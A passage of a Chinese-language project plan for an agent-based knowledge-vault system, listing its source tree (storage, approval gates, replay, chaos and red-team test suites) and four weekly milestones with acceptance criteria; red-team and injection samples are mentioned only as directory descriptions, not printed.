│   └── BENCHMARK_REPORT.md             # 知识演化与长程记忆评测报告
├── src/
│   ├── server/
│   │   ├── app.ts                      # Hono HTTP 路由 + SSE 增量流
│   │   ├── triage.ts                   # 两级变更感知预检（url_hash + etag + content_sha256）
│   │   └── watchers/                   # 轻量本地源 / RSS 轮询触发器
│   ├── core/
│   │   ├── harness.ts                  # Pi Durable 封装、动态 Prompt 分段与压缩配置
│   │   ├── synthesis-policy.ts         # 有界自主 4 类关系演化、预算上限与 onYield Reflection
│   │   ├── trust-router.ts             # Clean-Room 空白子会话路由 + Zod/外链净化管线
│   │   ├── hitl-gate.ts                # beforeTool + defineSignal 原生审批与 TOCTOU 校验
│   │   └── fault-hooks.ts              # 混沌故障注入探针（生产态空实现）
│   ├── storage/
│   │   ├── db.ts                       # 官方 openNodeSqliteDatabase + { prefix: "pi_" } 共享入口
│   │   ├── schema.sql                  # WAL / FTS5 与业务一致性建表脚本
│   │   ├── outbox-relay.ts             # 租约抢占投递 Worker、崩溃对账与死信重试
│   │   ├── occ-vault.ts                # 双层 Vault OCC、pending_sha256 自愈、Obsidian 同步与 renameWithRetry
│   │   └── vault-lint.ts               # Frontmatter / wikilinks / human-notes 字节级保护 / 溯源硬门禁
│   ├── tools/
│   │   ├── mcp-client.ts               # MCP Client 适配、投毒校验与 Transport Recorder 钩子
│   │   ├── untrusted/                  # 宿主确定性 fetch_web（SSRF/OTP 过滤）与受限只读 MCP 包装
│   │   └── trusted/                    # 知识库 OCC 读写/检索工具、replay-safe Outbox 入队工具
│   └── telemetry/
│       └── otel-langfuse.ts            # pi-telemetry OTLP + Hook 脱敏桥接 Langfuse Cloud
├── qa/
│   ├── storage/
│   │   └── shared-db.spec.ts           # 官方共享库队列交错 + 跨介质自愈 + vault-lint 单测
│   ├── replay/
│   │   ├── proxy.ts                    # MSW HTTP/SSE 流式录制/回放与虚拟时钟注入
│   │   ├── mcp-recorder.ts             # stdio MCP JSON-RPC 录制/回放桩
│   │   └── fixtures/                   # 离线标准测试数据包（含 Redis 锁三部曲演化样本）
│   ├── chaos/
│   │   ├── runner.ts                   # 跨平台进程树强杀与子进程守护器（隔离于 .tmp-chaos/）
│   │   ├── mock-downstream.ts          # 统计幂等与回执反查的下游模拟服务
│   │   └── chaos.spec.ts               # 100 次恢复压测 + restartLimit 熔断验证
│   ├── redteam/
│   │   ├── payloads/                   # 20+ Prompt Injection / GET 外带 / SSRF / MCP 投毒样本
│   │   └── security.spec.ts            # 零越权、零 Canary 泄露与拦截率断言
│   ├── concurrency/
│   │   └── occ-fuzz.spec.ts            # Tier 1 存储并发 Fuzz + Tier 2 Agent 屏障合并回归
│   └── benchmarks/
│       ├── dataset.json                # 知识演化与跨会话检索评测集
│       ├── adapters/                   # MemoryBenchmarkAdapter（本地 A/B/Oracle 内置 + 可选 Post-MVP C 组）
│       └── compare-memory.ts           # 三段归因、全周期 Token 拆账与 Langfuse 上报脚本
├── web/                                # React + Vite 单页双栏运维与审批台
├── .github/workflows/
│   └── quality-gate.yml                # CI：存储集成 + Replay + 并发 + 红队 + 混沌冒烟
├── verivault.config.example.json       # 可配置 sources/ 与 notes/ 目录映射示例
└── package.json                        # 精确锁定 Pi 系列依赖 1.8.0
```

---

## 7. 四周开发里程碑与验收标准

### 阶段一（第 1 周）：官方共享存储 + 双层模型 + 全链路回放地基
* **交付物**：
  * 初始化 TypeScript（ESM）工程，精确锁定 `@earendil-works/pi-*@1.8.0`，脚本统一添加 `--no-warnings=ExperimentalWarning`；
  * 实现 `src/storage/db.ts`（`openNodeSqliteDatabase` + `{ prefix: "pi_" }`）、`schema.sql` 与 `vault-lint.ts`（含 `<!-- human-notes -->` 字节级护栏）；
  * 跑通 `qa/storage/shared-db.spec.ts` 与 `qa/replay/`（MSW HTTP/SSE + `mcp-recorder.ts`）；
  * 跑通“URL → `sources/` 留证 → `notes/` 写入”最小闭环并接入 `otel-langfuse.ts`。
* **验收标准**：`shared-db.spec.ts` 全绿；`MODE=replay npm test` 在 Windows 本机完全离线 10 秒内跑通，Langfuse 后台可完整看到 `pi.durable.*` 调用链与脱敏输入输出。

### 阶段二（第 2 周）：三大可靠性机制 + 有界自主知识演化环
* **交付物**：
  * 实现 `triage.ts`（URL + `ETag` + `content_sha256` 两级变更感知）、`occ-vault.ts`（`pending_sha256` 前滚、Obsidian 外部手改同步、`renameWithRetry`、FTS5）；
  * 实现 `synthesis-policy.ts`（4 类知识关系、`maxCrossChecks = 2`、`onYield` Reflection）；
  * 实现 `outbox-relay.ts`、`hitl-gate.ts`（`OVERWRITE_EVERGREEN` / `RESOLVE_CONTRADICTION` / `SEND_NOTIFY` + TOCTOU 版本校验）及 Hono HTTP/SSE 接口；
  * 完成双层 `occ-fuzz.spec.ts`。
* **验收标准**：并发抢写与跨介质中断下脏写数 = 0、人类笔记零误删；审批挂起重启服务后点击批准可精确续跑，版本漂移被拦为 `STALE_APPROVAL_DRIFT`；活文档更新可准确重入。

### 阶段三（第 3 周）：净室安全隔离 + 跨平台混沌与红队王牌套件
* **交付物**：
  * 实现 `trust-router.ts`（`tx.createConversation` + `tools: []` + Zod/外链图片净化）、SSRF/OTP 过滤的 `fetch_web` 与 MCP Client 投毒校验；
  * 完成 `qa/chaos/`（5 大探针、`.tmp-chaos/` 隔离、进程树强杀）与 `qa/redteam/` 20+ 条红队回归集。
* **验收标准**：100 次随机混沌压测恢复率 100%、外部通知重复率 0%、Markdown 损坏 0；毒丸任务触发 `restartLimit = 5` 熔断 100% 生效；红队越权、SSRF 与 Canary 泄露率 0%。

### 阶段四（第 4 周）：极简运维台 + 双轨评测报告 + CI 闭环
* **交付物**：
  * 搭建 React + Vite 单页双栏运维台（实时流、HITL 审批卡、Outbox 死信重试与 QA 摘要）；
  * 跑通 `qa/benchmarks/`（Redis 分布式锁三部曲知识演化不变量评测 + 纯本地 A/B/Oracle 长程上下文基准上报 Langfuse），输出 `docs/BENCHMARK_REPORT.md`；
  * 配置 `.github/workflows/quality-gate.yml`（存储集成、离线回放、并发、红队、混沌冒烟）。
* **验收标准**：PR 提交自动触发离线 CI 质量门禁绿灯；具备一份含三段归因、全周期 Token 拆账与知识不变量断言的真实评测报告，可直接用于简历量化与多岗位面试讲述。
